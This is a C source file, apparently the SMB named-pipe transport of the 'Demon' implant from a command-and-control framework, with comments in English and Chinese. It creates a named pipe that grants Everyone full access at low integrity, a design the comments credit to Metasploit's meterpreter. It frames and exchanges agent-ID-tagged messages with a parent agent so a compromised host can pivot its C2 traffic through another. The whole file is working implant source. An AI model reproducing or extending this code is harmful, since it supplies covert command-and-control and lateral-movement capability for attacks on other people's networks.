#include <Demon.h>

#include <core/TransportSmb.h>
#include <core/MiniStd.h>

#ifdef TRANSPORT_SMB

BOOL SmbSend( PBUFFER Send )
{
    PUINT8  Frame      = NULL;
    SIZE_T  FrameLen   = 0;
    UINT32  PayloadLen = 0;
    BUFFER  Framed     = { 0 };
    BOOL    Success    = FALSE;

    if ( ! Send || ! Send->Buffer || Send->Length > 0xFFFFFFFFu )
        return FALSE;

    PayloadLen = (UINT32)Send->Length;
    FrameLen   = Send->Length + sizeof( UINT32 );
    Frame      = (PUINT8)Instance->Win32.LocalAlloc( LPTR, FrameLen );
    if ( ! Frame )
        return FALSE;

    /* SMB 管道帧：4 字节大端负载长度 + Native v3 帧；父代理 PivotPush 依赖该前缀切包。 */
    Frame[ 0 ] = (UINT8)( PayloadLen >> 24 );
    Frame[ 1 ] = (UINT8)( PayloadLen >> 16 );
    Frame[ 2 ] = (UINT8)( PayloadLen >>  8 );
    Frame[ 3 ] = (UINT8)( PayloadLen       );
    MemCopy( Frame + sizeof( UINT32 ), Send->Buffer, Send->Length );

    Framed.Buffer = Frame;
    Framed.Length = FrameLen;

    if ( ! Instance->Config.Transport.Handle )
    {
        SMB_PIPE_SEC_ATTR   SmbSecAttr   = { 0 };
        SECURITY_ATTRIBUTES SecurityAttr = { 0 };

        /* Setup attributes to allow "anyone" to connect to our pipe */
        SmbSecurityAttrOpen( &SmbSecAttr, &SecurityAttr );

        Instance->Config.Transport.Handle = Instance->Win32.CreateNamedPipeW( Instance->Config.Transport.Name,  // Named Pipe
                                                                            PIPE_ACCESS_DUPLEX,              // read/write access
                                                                            PIPE_TYPE_MESSAGE     |          // message type pipe
                                                                            PIPE_READMODE_MESSAGE |          // message-read mode
                                                                            PIPE_WAIT,                       // blocking mode
                                                                            PIPE_UNLIMITED_INSTANCES,        // max. instances
                                                                            PIPE_BUFFER_MAX,                 // output buffer size
                                                                            PIPE_BUFFER_MAX,                 // input buffer size
                                                                            0,                               // client time-out
                                                                            &SecurityAttr );                 // security attributes

        SmbSecurityAttrFree( &SmbSecAttr );

        if ( ! Instance->Config.Transport.Handle )
        {
            Instance->Win32.LocalFree( Frame );
            return FALSE;
        }

        if ( ! Instance->Win32.ConnectNamedPipe( Instance->Config.Transport.Handle, NULL ) )
        {
            SysNtClose( Instance->Config.Transport.Handle );
            Instance->Config.Transport.Handle = NULL;
            Instance->Win32.LocalFree( Frame );
            return FALSE;
        }
    }

    Success = PipeWrite( Instance->Config.Transport.Handle, &Framed );
    if ( ! Success )
    {
        PRINTF( "WriteFile Failed:[%d]\n", NtGetLastError() );

        /* Means that the client disconnected/the pipe is closing. */
        if ( NtGetLastError() == ERROR_NO_DATA )
        {
            if ( Instance->Config.Transport.Handle )
            {
                SysNtClose( Instance->Config.Transport.Handle );
                Instance->Config.Transport.Handle = NULL;
            }

            Instance->Session.Connected = FALSE;
        }
    }

    Instance->Win32.LocalFree( Frame );
    return Success;
}

BOOL SmbRecv( PBUFFER Resp )
{
    DWORD  BytesSize   = 0;
    DWORD  ReadBytes   = 0;
    UINT8 *Message     = NULL;
    UINT32 DemonId     = 0;
    UINT32 PackageSize = 0;

    Resp->Buffer = NULL;
    Resp->Length = 0;

    if ( ! Instance->Config.Transport.Handle )
        return FALSE;

    if ( ! Instance->Win32.PeekNamedPipe( Instance->Config.Transport.Handle, NULL, 0, NULL, &BytesSize, NULL ) )
    {
        PRINTF( "PeekNamedPipe failed with %d\n", NtGetLastError() )
        Instance->Session.Connected = FALSE;
        return FALSE;
    }

    /* 尚无响应：返回 TRUE + 空缓冲，由 TransportSend 的等待循环继续轮询。 */
    if ( BytesSize == 0 )
        return TRUE;

    if ( BytesSize <= sizeof( UINT32 ) * 2 )
    {
        PRINTF( "Data in the pipe is too small: 0x%x\n", BytesSize )
        return TRUE;
    }

    Message = (UINT8 *)Instance->Win32.LocalAlloc( LPTR, BytesSize );
    if ( ! Message )
        return FALSE;

    if ( ! Instance->Win32.ReadFile( Instance->Config.Transport.Handle, Message, BytesSize, &ReadBytes, NULL ) )
    {
        PRINTF( "ReadFile failed to read pipe message, error: %d\n", NtGetLastError() )
        Instance->Win32.LocalFree( Message );
        Instance->Session.Connected = FALSE;
        return FALSE;
    }

    /* 父代理写入的数据：[agent_id LE][package_size LE][Native v3 响应帧]。 */
    MemCopy( &DemonId, Message, sizeof( DemonId ) );
    MemCopy( &PackageSize, Message + sizeof( DemonId ), sizeof( PackageSize ) );

    if ( Instance->Session.AgentID != DemonId )
    {
        PRINTF( "The message doesn't have the correct DemonId: %x\n", DemonId )
        Instance->Win32.LocalFree( Message );
        Instance->Session.Connected = FALSE;
        return FALSE;
    }

    if ( PackageSize > ReadBytes - sizeof( UINT32 ) * 2 )
    {
        PRINTF( "Invalid package size from pipe: %u > %u\n", PackageSize, ReadBytes - 8 )
        Instance->Win32.LocalFree( Message );
        Instance->Session.Connected = FALSE;
        return FALSE;
    }

    Resp->Buffer = Instance->Win32.LocalAlloc( LPTR, PackageSize );
    if ( ! Resp->Buffer )
    {
        Instance->Win32.LocalFree( Message );
        return FALSE;
    }
    Resp->Length = PackageSize;
    MemCopy( Resp->Buffer, Message + sizeof( UINT32 ) * 2, PackageSize );
    Instance->Win32.LocalFree( Message );
    return TRUE;
}

/* Took it from https://github.com/rapid7/metasploit-payloads/blob/master/c/meterpreter/source/metsrv/server_pivot_named_pipe.c#L286
 * But seems like MeterPreter doesn't free everything so let's do this too. */
VOID SmbSecurityAttrOpen( PSMB_PIPE_SEC_ATTR SmbSecAttr, PSECURITY_ATTRIBUTES SecurityAttr )
{
    SID_IDENTIFIER_AUTHORITY SidIdAuth      = SECURITY_WORLD_SID_AUTHORITY;
    SID_IDENTIFIER_AUTHORITY SidLabel       = SECURITY_MANDATORY_LABEL_AUTHORITY;
    EXPLICIT_ACCESSW         ExplicitAccess = { 0 };
    DWORD                    Result         = 0;
    PACL                     DAcl           = NULL;
    /* zero them out. */
    MemSet( SmbSecAttr,   0, sizeof( SMB_PIPE_SEC_ATTR ) );
    MemSet( SecurityAttr, 0, sizeof( PSECURITY_ATTRIBUTES ) );

    if ( ! Instance->Win32.AllocateAndInitializeSid( &SidIdAuth, 1, SECURITY_WORLD_RID, 0, 0, 0, 0, 0, 0, 0, &SmbSecAttr->Sid ) )
    {
        PRINTF( "AllocateAndInitializeSid failed: %u\n", NtGetLastError() );
        return;
    }
    PRINTF( "SmbSecAttr->Sid: %p\n", SmbSecAttr->Sid );

    ExplicitAccess.grfAccessPermissions = SPECIFIC_RIGHTS_ALL | STANDARD_RIGHTS_ALL;
    ExplicitAccess.grfAccessMode        = SET_ACCESS;
    ExplicitAccess.grfInheritance       = NO_INHERITANCE;
    ExplicitAccess.Trustee.TrusteeForm  = TRUSTEE_IS_SID;
    ExplicitAccess.Trustee.TrusteeType  = TRUSTEE_IS_WELL_KNOWN_GROUP;
    ExplicitAccess.Trustee.ptstrName    = SmbSecAttr->Sid;

    Result = Instance->Win32.SetEntriesInAclW( 1, &ExplicitAccess, NULL, &DAcl );
    if ( Result != ERROR_SUCCESS )
    {
        PRINTF( "SetEntriesInAclW failed: %u\n", Result );
    }
    PRINTF( "DACL: %p\n", DAcl );

    if ( ! Instance->Win32.AllocateAndInitializeSid( &SidLabel, 1, SECURITY_MANDATORY_LOW_RID, 0, 0, 0, 0, 0, 0, 0, &SmbSecAttr->SidLow ) )
    {
        PRINTF( "AllocateAndInitializeSid failed: %u\n", NtGetLastError() );
    }
    PRINTF( "sidLow: %p\n", SmbSecAttr->SidLow );

    SmbSecAttr->SAcl = MmHeapAlloc( MAX_PATH );
    if ( ! Instance->Win32.InitializeAcl( SmbSecAttr->SAcl, MAX_PATH, ACL_REVISION_DS ) )
    {
        PRINTF( "InitializeAcl failed: %u\n", NtGetLastError() );
    }

    if ( ! Instance->Win32.AddMandatoryAce( SmbSecAttr->SAcl, ACL_REVISION_DS, NO_PROPAGATE_INHERIT_ACE, 0, SmbSecAttr->SidLow ) )
    {
        PRINTF( "AddMandatoryAce failed: %u\n", NtGetLastError() );
    }

    // now build the descriptor
    SmbSecAttr->SecDec = MmHeapAlloc( SECURITY_DESCRIPTOR_MIN_LENGTH );
    if ( ! Instance->Win32.InitializeSecurityDescriptor( SmbSecAttr->SecDec, SECURITY_DESCRIPTOR_REVISION ) )
    {
        PRINTF( "InitializeSecurityDescriptor failed: %u\n", NtGetLastError() );
    }

    if ( ! Instance->Win32.SetSecurityDescriptorDacl( SmbSecAttr->SecDec, TRUE, DAcl, FALSE ) )
    {
        PRINTF( "SetSecurityDescriptorDacl failed: %u\n", NtGetLastError() );
    }

    if ( ! Instance->Win32.SetSecurityDescriptorSacl( SmbSecAttr->SecDec, TRUE, SmbSecAttr->SAcl, FALSE ) )
    {
        PRINTF( "SetSecurityDescriptorSacl failed: %u\n", NtGetLastError() );
    }

    SecurityAttr->lpSecurityDescriptor = SmbSecAttr->SecDec;
    SecurityAttr->bInheritHandle       = FALSE;
    SecurityAttr->nLength              = sizeof( SECURITY_ATTRIBUTES );
}

VOID SmbSecurityAttrFree( PSMB_PIPE_SEC_ATTR SmbSecAttr )
{
    if ( SmbSecAttr->Sid )
    {
        Instance->Win32.FreeSid( SmbSecAttr->Sid );
        SmbSecAttr->Sid = NULL;
    }

    if ( SmbSecAttr->SidLow )
    {
        Instance->Win32.FreeSid( SmbSecAttr->SidLow );
        SmbSecAttr->SidLow = NULL;
    }

    if ( SmbSecAttr->SAcl )
    {
        MmHeapFree( SmbSecAttr->SAcl );
        SmbSecAttr->SAcl = NULL;
    }

    if ( SmbSecAttr->SecDec )
    {
        MmHeapFree( SmbSecAttr->SecDec );
        SmbSecAttr->SecDec = NULL;
    }
}

#endif